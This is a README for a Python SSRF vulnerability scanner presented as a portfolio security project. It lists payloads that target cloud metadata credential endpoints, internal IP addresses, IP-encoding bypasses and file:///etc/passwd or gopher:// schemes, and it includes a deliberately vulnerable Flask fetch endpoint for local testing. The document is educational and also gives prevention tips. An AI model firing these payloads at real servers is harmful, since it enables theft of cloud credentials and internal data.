# 🔍 SSRF Scanner

> A professional-grade **Server-Side Request Forgery** vulnerability scanner built in Python — designed as a clean, portfolio-ready security research tool.

```
   ███████╗███████╗██████╗ ███████╗    ███████╗ ██████╗ █████╗ ███╗   ██╗
   ██╔════╝██╔════╝██╔══██╗██╔════╝    ██╔════╝██╔════╝██╔══██╗████╗  ██║
   ███████╗███████╗██████╔╝█████╗      ███████╗██║     ███████║██╔██╗ ██║
   ╚════██║╚════██║██╔══██╗██╔══╝      ╚════██║██║     ██╔══██║██║╚██╗██║
   ███████║███████║██║  ██║██║         ███████║╚██████╗██║  ██║██║ ╚████║
   ╚══════╝╚══════╝╚═╝  ╚═╝╚═╝         ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
         Server-Side Request Forgery Scanner  |  v1.0.0
```

---

## ⚠️ Ethical Usage Warning

> **This tool is for authorized security testing and educational purposes ONLY.**
> Using this scanner against systems you do not own or lack explicit written permission to test may be **illegal** and **unethical**.
> The author assumes **no liability** for misuse.

---

## 📖 Table of Contents

- [What is SSRF?](#what-is-ssrf)
- [Features](#features)
- [Installation](#installation)
- [Usage](#usage)
- [Examples](#examples)
- [Payload Categories](#payload-categories)
- [Output Files](#output-files)
- [Local Test Lab](#local-test-lab)
- [Limitations](#limitations)
- [What I Learned](#what-i-learned)
- [Prevention Tips](#prevention-tips)

---

## 🔐 What is SSRF?

**Server-Side Request Forgery (SSRF)** is a web security vulnerability that allows an attacker to trick a server into making HTTP requests on their behalf — typically to internal resources that are not publicly accessible.

A classic example:
```
# Legitimate use:
GET /fetch?url=https://cdn.example.com/image.jpg

# SSRF attack:
GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

If the server doesn't validate the `url` parameter, it will fetch the AWS metadata endpoint and **return cloud credentials** to the attacker.

---

## ✨ Features

| Feature | Details |
|---|---|
| **40+ SSRF Payloads** | Organized by category — classic, cloud, bypass, protocol, DNS |
| **Multi-heuristic Detection** | Keyword matching, status code, response size, and time anomalies |
| **Cloud Metadata Coverage** | AWS IMDSv1, GCP, Azure, DigitalOcean |
| **Bypass Techniques** | Decimal/octal/hex IP, URL encoding, `@` tricks, alternative protocols |
| **Progress Bar** | Live progress display with `tqdm` |
| **Colored Output** | Clean terminal UI with `colorama` |
| **Dual Report Output** | Human-readable `.txt` + machine-readable `.json` |
| **Rate Limiting** | Configurable delay between requests |
| **Custom Headers/Cookies** | Full session customization |
| **GET & POST Support** | Choose your injection method |
| **Baseline Analysis** | Compares responses against a clean baseline |

---

## 🛠 Installation

```bash
# 1. Clone the repository
git clone https://github.com/yourusername/ssrf-scanner.git
cd ssrf-scanner

# 2. (Recommended) Create a virtual environment
python -m venv venv
source venv/bin/activate        # Linux / macOS
venv\Scripts\activate           # Windows

# 3. Install dependencies
pip install -r requirements.txt

# 4. Run!
python ssrf_scanner.py --help
```

**Requirements:**
- Python 3.8+
- `requests` ≥ 2.31.0
- `colorama` ≥ 0.4.6
- `tqdm` ≥ 4.66.0

---

## 🚀 Usage

```
usage: ssrf_scanner.py [-h] -u URL -p PARAM [-m {GET,POST}]
                       [-H HEADER] [-c COOKIE] [-t TIMEOUT]
                       [--delay DELAY] [-o OUTPUT] [--json-output JSON_OUTPUT]

Arguments:
  -u, --url           Target URL  (required)
  -p, --param         Vulnerable parameter name  (required)
  -m, --method        HTTP method: GET or POST  (default: GET)
  -H, --headers       Custom header as 'Key: Value'  (repeatable)
  -c, --cookies       Cookie as 'name=value'  (repeatable)
  -t, --timeout       Request timeout in seconds  (default: 8)
  --delay             Seconds between requests for rate limiting  (default: 0)
  -o, --output        Text report output path  (default: ssrf_report.txt)
  --json-output       JSON log output path  (default: ssrf_log.json)
  -v, --version       Show version and exit
```

---

## 💡 Examples

### Basic GET scan
```bash
python ssrf_scanner.py -u "http://localhost:5000/fetch" -p url
```

### POST method scan
```bash
python ssrf_scanner.py -u "http://target.com/api/load" -p dest -m POST
```

### Authenticated scan with custom headers and cookies
```bash
python ssrf_scanner.py \
  -u "http://target.com/proxy" \
  -p image \
  -H "Authorization: Bearer eyJhbGci..." \
  -H "X-Internal-Key: secret123" \
  -c "session=abc123" \
  -c "csrftoken=xyz987"
```

### Slow/stealthy scan with rate limiting
```bash
python ssrf_scanner.py -u "http://target.com/fetch" -p url --delay 2 -t 15
```

### Custom report paths
```bash
python ssrf_scanner.py \
  -u "http://target.com/fetch" \
  -p url \
  -o reports/my_report.txt \
  --json-output reports/my_log.json
```

---

## 📦 Payload Categories

| Category | Examples |
|---|---|
| **Classic** | `http://127.0.0.1`, `http://localhost`, `http://0.0.0.0` |
| **IPv6** | `http://[::1]`, `http://[::ffff:127.0.0.1]` |
| **AWS** | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` |
| **GCP** | `http://metadata.google.internal/computeMetadata/v1/` |
| **Azure** | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` |
| **Internal Networks** | `http://192.168.1.1`, `http://10.0.0.1`, `http://172.16.0.1` |
| **Bypass - Decimal** | `http://2130706433` (127.0.0.1 as integer) |
| **Bypass - Octal** | `http://0177.0.0.1` |
| **Bypass - Hex** | `http://0x7f000001` |
| **Bypass - Protocol** | `file:///etc/passwd`, `dict://127.0.0.1:6379/info`, `gopher://` |
| **Bypass - Encoding** | `http://%31%32%37%2e%30%2e%30%2e%31` |
| **DNS** | `http://localtest.me`, `http://nip.io` domains |
| **Kubernetes** | `http://kubernetes.default.svc.cluster.local` |

---

## 📄 Output Files

### `ssrf_report.txt` (Human-readable)
```
SSRF SCAN REPORT
Generated : 2024-11-20 14:32:01
============================================================

[VULNERABLE] Payload     : http://169.254.169.254/latest/meta-data/
             Category    : AWS
             Reason      : Sensitive keyword(s): ['ami-id', 'instance-id']
             Status Code : 200
             Resp. Size  : 482 bytes
             Resp. Time  : 0.43s
             Keywords    : ami-id, instance-id, hostname
------------------------------------------------------------

SCAN SUMMARY
============================================================
Total Payloads : 47
Vulnerable     : 1
Duration       : 38.21s
```

### `ssrf_log.json` (Machine-readable)
```json
{
    "scan_metadata": {
        "target_url": "http://localhost:5000/fetch",
        "parameter": "url",
        "total_tested": 47,
        "total_hits": 1
    },
    "findings": [
        {
            "payload": "http://169.254.169.254/latest/meta-data/",
            "category": "AWS",
            "reason": "Sensitive keyword(s) in response: ['ami-id']",
            "status_code": 200,
            "response_size": 482,
            "response_time": 0.43,
            "matched_keywords": ["ami-id", "instance-id"],
            "snippet": "ami-id\nami-launch-index\nami-manifest-path..."
        }
    ]
}
```

---

## 🧪 Local Test Lab

Spin up a **deliberately vulnerable Flask app** to safely test the scanner:

```python
# vulnerable_app.py
from flask import Flask, request
import requests

app = Flask(__name__)

@app.route('/fetch')
def fetch():
    url = request.args.get('url', '')
    if not url:
        return "Missing 'url' parameter", 400
    try:
        r = requests.get(url, timeout=5)
        return r.text, r.status_code
    except Exception as e:
        return str(e), 500

if __name__ == '__main__':
    app.run(debug=True, port=5000)
```

```bash
# Terminal 1: Start the vulnerable app
pip install flask
python vulnerable_app.py

# Terminal 2: Run the scanner against it
python ssrf_scanner.py -u "http://localhost:5000/fetch" -p url
```

---

## ⚠️ Limitations

1. **No blind SSRF detection** — The scanner only detects in-band responses. For blind SSRF, replace DNS payload URLs with your Burp Collaborator / [Interactsh](https://github.com/projectdiscovery/interactsh) URL and monitor externally.

2. **IMDSv2 not bypassed** — AWS IMDSv2 requires a `PUT` request with a `X-aws-ec2-metadata-token-ttl-seconds` header. This scanner uses IMDSv1 payloads only.

3. **WAF evasion is limited** — Advanced WAFs may block many of these payloads. Manual bypass testing may be needed.

4. **No concurrent scanning** — Requests run sequentially. Multi-threading was intentionally omitted to keep the code simple and avoid accidental DoS.

5. **False positives possible** — Time and size anomaly heuristics may fire on slow or variable-response APIs. Always verify findings manually.

6. **HTTPS certificate validation disabled** — To reach internal hosts. Do not use this behavior in production code.

---

## 🎓 What I Learned

Building this scanner taught me:

- **How SSRF works in practice** — Understanding why server-side URL fetching without validation is dangerous.
- **Detection heuristics** — How to design multi-signal detection (keywords + timing + size) to reduce false negatives.
- **IP representation tricks** — Decimal, octal, and hex forms of `127.0.0.1` all reach localhost, showing how naive blocklists fail.
- **Cloud metadata services** — How AWS, GCP, and Azure expose instance metadata at `169.254.169.254`, and why this is high-impact in SSRF scenarios.
- **Python project structure** — Organizing a CLI tool with `argparse`, session reuse, modular functions, logging, and clean output.
- **Responsible disclosure** — The importance of ethical banners, clear warnings, and building tools with defensive commentary.

---

## 🛡 Prevention Tips (for Developers)

```
1. ✅ Use an ALLOWLIST of permitted URLs/domains — never a blocklist.
2. ✅ Resolve destination IPs and reject all RFC-1918 private ranges.
3. ✅ Disable unnecessary URL schemes: file://, gopher://, dict://, sftp://.
4. ✅ Never return raw server responses from outbound requests to users.
5. ✅ Use a dedicated, hardened HTTP client that enforces URL validation.
6. ✅ Apply firewall rules to block outbound app traffic to 169.254.0.0/16.
7. ✅ Enable AWS IMDSv2 (token-based) to mitigate cloud credential theft.
8. ✅ Run application servers with minimal outbound network permissions.
```

---

## 📝 License

MIT License — for educational and authorized security research purposes only.

---

*Built with 🐍 Python 3 | Part of a cybersecurity learning portfolio*
